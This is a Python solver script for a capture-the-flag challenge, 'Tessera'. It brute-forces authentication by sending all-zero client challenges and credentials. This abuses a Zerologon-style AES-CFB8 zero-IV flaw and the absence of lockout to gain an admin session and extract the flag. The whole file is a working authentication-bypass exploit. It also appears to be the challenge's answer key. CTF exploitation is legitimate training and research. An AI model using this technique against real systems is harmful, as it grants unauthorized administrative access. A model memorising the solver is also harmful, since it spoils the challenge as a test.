#!/usr/bin/env python3
"""Solver for Tessera.

The server authenticates a client by recomputing ComputeNetlogonCredential-style
AES-CFB8 over the client challenge, under a per-handshake session key and a fixed
all-zero IV. For 1 in 256 session keys, encrypting an all-zero challenge yields an
all-zero credential. We pick an all-zero client challenge and all-zero credential
and retry: each handshake uses a fresh (random) server challenge, so the session
key is uniformly random, and there is no account lockout. On a lucky key the auth
succeeds and the session is marked as admin.

Standard library only. Usage: solve.py [base_url] [--admin NAME] [--max N]
"""

import argparse
import http.client
import http.cookiejar
import json
import re
import sys
import urllib.error
import urllib.request

ZERO = "00" * 8

# Transient transport failures (timeouts, resets, truncated/early-closed
# responses). A read timeout raises socket.timeout and a dropped connection
# raises an http.client error, so neither is a plain URLError.
TRANSIENT = (http.client.HTTPException, OSError)


def post_json(opener, base, path, payload):
    data = json.dumps(payload).encode()
    req = urllib.request.Request(
        base + path, data=data, headers={"Content-Type": "application/json"}
    )
    try:
        with opener.open(req, timeout=10) as resp:
            body = resp.read().decode()
        parsed = json.loads(body) if body else {}
        return resp.status, parsed if isinstance(parsed, dict) else {}
    except urllib.error.HTTPError as e:
        try:
            parsed = json.loads(e.read().decode())
        except Exception:
            parsed = {}
        return e.code, parsed if isinstance(parsed, dict) else {}
    except TRANSIENT:
        # let the caller retry
        return None, {}


def solve(base, admin, max_tries):
    jar = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))

    for attempt in range(1, max_tries + 1):
        status, chal = post_json(opener, base, "/api/challenge", {"username": admin})
        server_challenge = chal.get("server_challenge")
        if not server_challenge:
            if status == 404:
                # a real misconfiguration (wrong --admin name), not transient
                print(f"challenge failed: {chal}", file=sys.stderr)
                return None
            # transient network/5xx error — skip this attempt and retry
            continue

        _, auth = post_json(
            opener,
            base,
            "/api/auth",
            {
                "username": admin,
                "client_challenge": ZERO,
                "client_credential": ZERO,
                "server_challenge": server_challenge,
            },
        )
        if auth.get("authenticated"):
            print(
                f"authenticated as {admin} after {attempt} attempt(s)", file=sys.stderr
            )
            # The admin session cookie is set now, so retry the dashboard fetch
            # through a transient failure rather than losing the solved session.
            body = None
            for _ in range(5):
                try:
                    with opener.open(base + "/dashboard", timeout=10) as resp:
                        body = resp.read().decode()
                    break
                except TRANSIENT:
                    continue
            if body is None:
                print("authenticated but dashboard fetch failed", file=sys.stderr)
                return None
            m = re.search(r"CYBLTZ2026\{[^}]*\}", body)
            if m:
                return m.group(0)
            print("authenticated but no flag found on dashboard", file=sys.stderr)
            return None

    print(f"gave up after {max_tries} attempts", file=sys.stderr)
    return None


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("base", nargs="?", default="http://127.0.0.1:22021")
    parser.add_argument("--admin", default="controller")
    parser.add_argument("--max", type=int, default=4096)
    args = parser.parse_args()

    flag = solve(args.base.rstrip("/"), args.admin, args.max)
    if flag:
        print(flag)
        return 0
    return 1


if __name__ == "__main__":
    sys.exit(main())
